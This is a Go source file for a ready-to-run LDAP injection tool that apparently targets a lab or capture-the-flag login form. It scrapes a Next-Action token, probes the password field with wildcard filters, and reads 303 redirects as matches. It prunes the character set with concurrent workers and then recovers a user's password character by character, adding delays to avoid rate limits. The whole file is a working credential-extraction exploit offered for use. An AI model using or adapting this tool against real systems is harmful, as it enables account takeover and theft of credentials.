package main

import (
	"bufio"
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"
)

// ── ANSI colours ─────────────────────────────────────────────────────────────

const (
	Green  = "\033[32m"
	Red    = "\033[31m"
	Cyan   = "\033[36m"
	Yellow = "\033[33m"
	Reset  = "\033[0m"
)

// ── Charset ───────────────────────────────────────────────────────────────────

// DefaultCharset covers lowercase, uppercase, digits, and common specials.
// Specials that are LDAP wildcards (* \ NUL) are intentionally excluded.
const DefaultCharset = "abcdefghijklmnopqrstuvwxyz" +
	"ABCDEFGHIJKLMNOPQRSTUVWXYZ" +
	"0123456789" +
	"!@#$%^&()-_=+[]{}|;:,.<>?"

// ── Config ────────────────────────────────────────────────────────────────────

// Config holds all runtime parameters.
type Config struct {
	URL         string
	Username    string
	Charset     string
	Concurrency int           // parallel workers for pruning
	Delay       time.Duration // per-request delay (avoid rate-limiting)
	Timeout     time.Duration // HTTP client timeout
}

func DefaultConfig() Config {
	return Config{
		Charset:     DefaultCharset,
		Concurrency: 8,
		Delay:       30 * time.Millisecond,
		Timeout:     10 * time.Second,
	}
}

// ── LdapInjector ─────────────────────────────────────────────────────────────

type LdapInjector struct {
	cfg        Config
	client     *http.Client
	nextAction string
}

func NewLdapInjector(cfg Config) (*LdapInjector, error) {
	li := &LdapInjector{
		cfg: cfg,
		client: &http.Client{
			Timeout: cfg.Timeout,
			CheckRedirect: func(*http.Request, []*http.Request) error {
				return http.ErrUseLastResponse
			},
		},
	}

	PrintInfo("Fetching Next-Action token...")
	na, err := li.fetchNextAction()
	if err != nil {
		return nil, fmt.Errorf("fetch Next-Action: %w", err)
	}
	li.nextAction = na
	PrintSuccess("Next-Action token retrieved: " + na[:8] + "...")
	return li, nil
}

// ── HTTP helpers ──────────────────────────────────────────────────────────────

func (li *LdapInjector) fetchNextAction() (string, error) {
	resp, err := li.client.Get(li.cfg.URL)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", err
	}
	return extractNextAction(string(body))
}

var nextActionRe = regexp.MustCompile(
	`<input[^>]+name="\$ACTION_1:0"[^>]+value="[^"]*id&quot;:&quot;([a-f0-9]{40})`,
)

func extractNextAction(html string) (string, error) {
	m := nextActionRe.FindStringSubmatch(html)
	if len(m) < 2 {
		return "", fmt.Errorf("Next-Action ID not found in page source")
	}
	return m[1], nil
}

// testPassword returns true when the server responds with a 303 redirect,
// indicating the injected credential matched.
func (li *LdapInjector) testPassword(ctx context.Context, password string) (bool, error) {
	if li.cfg.Delay > 0 {
		time.Sleep(li.cfg.Delay)
	}

	payload := fmt.Sprintf(
		"1_ldap-username=%s&1_ldap-secret=%s&0=[{},\"$K1\"]",
		li.cfg.Username, password,
	)

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, li.cfg.URL,
		bytes.NewBufferString(payload))
	if err != nil {
		return false, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("Next-Action", li.nextAction)

	resp, err := li.client.Do(req)
	if err != nil {
		return false, err
	}
	resp.Body.Close()

	return resp.StatusCode == http.StatusSeeOther, nil
}

// ── Charset pruning ───────────────────────────────────────────────────────────

// PruneCharset removes characters that never appear in the target password
// by probing "*<char>*". Runs workers concurrently up to cfg.Concurrency.
func (li *LdapInjector) PruneCharset(ctx context.Context) error {
	PrintInfo(fmt.Sprintf("Pruning charset (%d chars, %d workers)...",
		len(li.cfg.Charset), li.cfg.Concurrency))

	type result struct {
		char rune
		keep bool
	}

	chars := []rune(li.cfg.Charset)
	results := make([]result, len(chars))
	sem := make(chan struct{}, li.cfg.Concurrency)
	var wg sync.WaitGroup

	for i, c := range chars {
		wg.Add(1)
		sem <- struct{}{}
		go func(idx int, ch rune) {
			defer wg.Done()
			defer func() { <-sem }()

			ok, err := li.testPassword(ctx, fmt.Sprintf("*%s*", string(ch)))
			if err != nil {
				PrintError(fmt.Sprintf("Error probing '%s': %v", string(ch), err))
			}
			results[idx] = result{ch, ok}
		}(i, c)
	}
	wg.Wait()

	var kept strings.Builder
	for _, r := range results {
		if r.keep {
			kept.WriteRune(r.char)
		}
	}
	li.cfg.Charset = kept.String()

	if li.cfg.Charset == "" {
		return fmt.Errorf("charset is empty after pruning — no matching characters found")
	}
	PrintSuccess(fmt.Sprintf("Pruned charset (%d chars): %s", len(li.cfg.Charset), li.cfg.Charset))
	return nil
}

// ── Brute-force ───────────────────────────────────────────────────────────────

// Brute extracts the full password character by character.
func (li *LdapInjector) Brute(ctx context.Context) (string, error) {
	var result strings.Builder
	PrintInfo("Starting brute-force...")

	for {
		found, err := li.nextChar(ctx, result.String())
		if err != nil {
			return "", err
		}
		if found == 0 {
			break
		}
		result.WriteRune(found)
		PrintProgress(fmt.Sprintf("Current: %s", result.String()))
	}

	if result.Len() == 0 {
		return "", fmt.Errorf("no password recovered — try expanding the charset")
	}
	return result.String(), nil
}

// nextChar returns the next character that extends the known prefix,
// or 0 if the prefix is the complete password.
func (li *LdapInjector) nextChar(ctx context.Context, prefix string) (rune, error) {
	for _, c := range li.cfg.Charset {
		probe := fmt.Sprintf("%s%s*", prefix, string(c))
		ok, err := li.testPassword(ctx, probe)
		if err != nil {
			return 0, err
		}
		if ok {
			PrintDebug(fmt.Sprintf("Hit: %s", probe))
			return c, nil
		}
		PrintDebug(fmt.Sprintf("Miss: %s", probe))
	}
	return 0, nil
}

// ── CLI output ────────────────────────────────────────────────────────────────

func PrintBanner() {
	fmt.Println(Cyan + `
    ____        _           __  ____  ___    ____ 
   /  _/___    (_)__  _____/ /_/ __ \\/   |  / __ \
   / // __ \  / / _ \/ ___/ __/ / / / /| | / /_/ /
 _/ // / / / / /  __/ /__/ /_/ /_/ / ___ |/ ____/ 
/___/_/ /_/_/ /\___/\___/\__/_____/_/  |_/_/      
         /___/                                    
` + Reset)
}

func PrintInfo(msg string)     { fmt.Println(Cyan + "[*] " + msg + Reset) }
func PrintSuccess(msg string)  { fmt.Println(Green + "[+] " + msg + Reset) }
func PrintError(msg string)    { fmt.Println(Red + "[-] " + msg + Reset) }
func PrintProgress(msg string) { fmt.Println(Green + "[>] " + msg + Reset) }
func PrintDebug(msg string) {
	fmt.Print(Yellow + "[~] " + msg + "\r" + Reset)
}

// ── Prompt helper ─────────────────────────────────────────────────────────────

func prompt(reader *bufio.Reader, label, defaultVal string) string {
	if defaultVal != "" {
		fmt.Printf("%s%s [%s]: %s", Green, label, defaultVal, Reset)
	} else {
		fmt.Printf("%s%s: %s", Green, label, Reset)
	}
	val, _ := reader.ReadString('\n')
	val = strings.TrimSpace(val)
	if val == "" {
		return defaultVal
	}
	return val
}

// ── main ──────────────────────────────────────────────────────────────────────

func main() {
	reader := bufio.NewReader(os.Stdin)
	PrintBanner()

	cfg := DefaultConfig()

	cfg.URL = prompt(reader, "Target URL", "")
	if cfg.URL == "" {
		PrintError("URL is required.")
		os.Exit(1)
	}

	cfg.Username = prompt(reader, "Username", "gitea_temp_principal")

	// Optional overrides
	if custom := prompt(reader, "Custom charset (leave blank for default)", ""); custom != "" {
		cfg.Charset = custom
	}

	ctx := context.Background()

	injector, err := NewLdapInjector(cfg)
	if err != nil {
		PrintError("Initialisation failed: " + err.Error())
		os.Exit(1)
	}

	PrintInfo("Charset before pruning: " + injector.cfg.Charset)

	if err := injector.PruneCharset(ctx); err != nil {
		PrintError("Pruning failed: " + err.Error())
		os.Exit(1)
	}

	password, err := injector.Brute(ctx)
	if err != nil {
		PrintError("Brute-force failed: " + err.Error())
		os.Exit(1)
	}

	PrintSuccess("Password recovered: " + password)
}
